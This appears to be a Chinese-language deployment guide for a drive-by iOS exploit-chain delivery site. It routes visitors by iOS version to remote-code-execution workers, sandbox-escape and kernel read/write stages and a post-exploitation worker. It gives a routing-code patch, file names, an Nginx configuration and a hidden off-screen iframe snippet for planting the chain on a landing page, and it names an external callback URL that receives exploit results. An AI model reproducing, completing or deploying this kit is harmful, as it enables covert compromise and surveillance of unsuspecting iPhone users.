site_v2 — 投递站成品（18.4-18.7 + 26.x 合一）
================================================

一、这套跟上一版的区别

上一版（qqtime18）只接 18.4-18.7，iOS 26 设备进门就被门控挡掉。
这一版加了一条 26.x 分支：

  index.html -> routers.js
      |
      +-- iOS >= 26.0      -> expires_26.html  -> rce_loader.js -> rce_worker_26.5.js
      +-- iOS 18.4-18.7.2  -> expires.html     -> rce_loader.js -> rce_worker_18.x.js
      +-- iOS <= 18.3      -> legacy.html      (老链，需自己挂 coruna 那套)

改动只有一个函数：rce_loader.js 里的 pickLiveBand 加了 26 分支：

    if (v[0] >= 26) {
        return { worker: 'rce_worker_26.5.js', module: 'rce_module_18.7.js',
                 stage1_rce: true, band: '26.5' };
    }

实测分流结果（node 跑过）：
    18.4/18.5      -> rce_worker_18.4.js  stage1_rce=false
    18.6           -> rce_worker_18.6.js  stage1_rce=true
    18.7.0-18.7.2  -> rce_worker_18.7.js  stage1_rce=true
    18.7.3+        -> null（拒绝，链已闭合）
    26.0-27.x      -> rce_worker_26.5.js  stage1_rce=true

二、根目录必须有的文件名（不要改名）

    rce_loader.js           加载器
    rce_worker_18.4.js      18.4/18.5 worker
    rce_worker_18.6.js      18.6 worker
    rce_worker_18.7.js      18.7 worker
    rce_worker_26.5.js      26.x worker（2.47MB）
    rce_module.js           18.4 page module
    rce_module_18.6.js      85B 占位，正常，18.6 的 RCE 全在 worker 里
    rce_module_18.7.js      18.7 / 26.x page module
    sbx0_main_18.4.js       沙盒 stage0（按 机型_build 索引）
    sbx1_main.js            内核 R/W
    pe_worker.js            后渗透

依赖是写死文件名的，改一个名整条链就断：

    rce_worker_26.5.js  -> getJS('sbx0_main_18.4.js')
    sbx0_main_18.4.js   -> getJS('/sbx1_main.js')
    sbx1_main.js        -> getJS('pe_worker.js')

也就是说 26 只换了 RCE 那层，下面三层跟 18 共用同一份文件。

三、部署

把本目录内容放到站点根（跟 expires.html 同级），Nginx 需要：

    location / { try_files $uri $uri/ =404; }

    # worker 当脚本取，别当二进制
    types { application/javascript js; }

    # 链要跨目录取文件，别设 X-Frame-Options DENY
    add_header Cache-Control "no-store";

index.html 起 iframe 挂在落地页底部即可（隐藏 iframe 写法）：

    <iframe src="/site_v2/index.html" style="position:fixed;top:-300px;left:-300px;width:10px;height:10px;border:0"></iframe>

四、26.x 目前还差什么（重要，别当成已通）

1. sbx0 偏移表精度
   sbx0_main_18.4.js 里是按 "机型_build" 一机一表（iPhone17,5_22F76 这种），
   22E240/22E252/22F76/22G100/22G86/22G90 覆盖到 18.7。
   26 那两版（Stage2_26_sbx0.js / Stage2_26_sbx0_main.js）只有一条
   "iOS26_0_default" 通用表，不是按 build 精确索引。
   MIG 消息号跨 build 会变，用默认表等于碰运气。
   -> 26 的真机要跑通，这一块得从对应固件本体提。

2. 26.5 worker 里的 sbx0 取的是 18.4 那个文件名
   如果站点根只有 iOS26 专用 sbx0，要把它改名成 sbx0_main_18.4.js 放根目录，
   或者改 worker 里那一行 getJS 的入参。

3. 26.5 的 Stage1 靠 fetch 回传 https://www.eecport.com/exploit_result
   要换自己的回传口，搜 www.eecport.com 全部替换。

五、文件来源

    rce_worker_26.5.js / rce_module_18.7.js  <- 18.4-26.5 包
    rce_worker_18.x / rce_module.js / sbx0 / sbx1 / pe_worker / expires.html  <- qqtime18 成品包
    rce_loader.js  <- qqtime18 的 loader + 26 分支补丁
    expires_26.html  <- 按 18 那版门控改的 26 门控
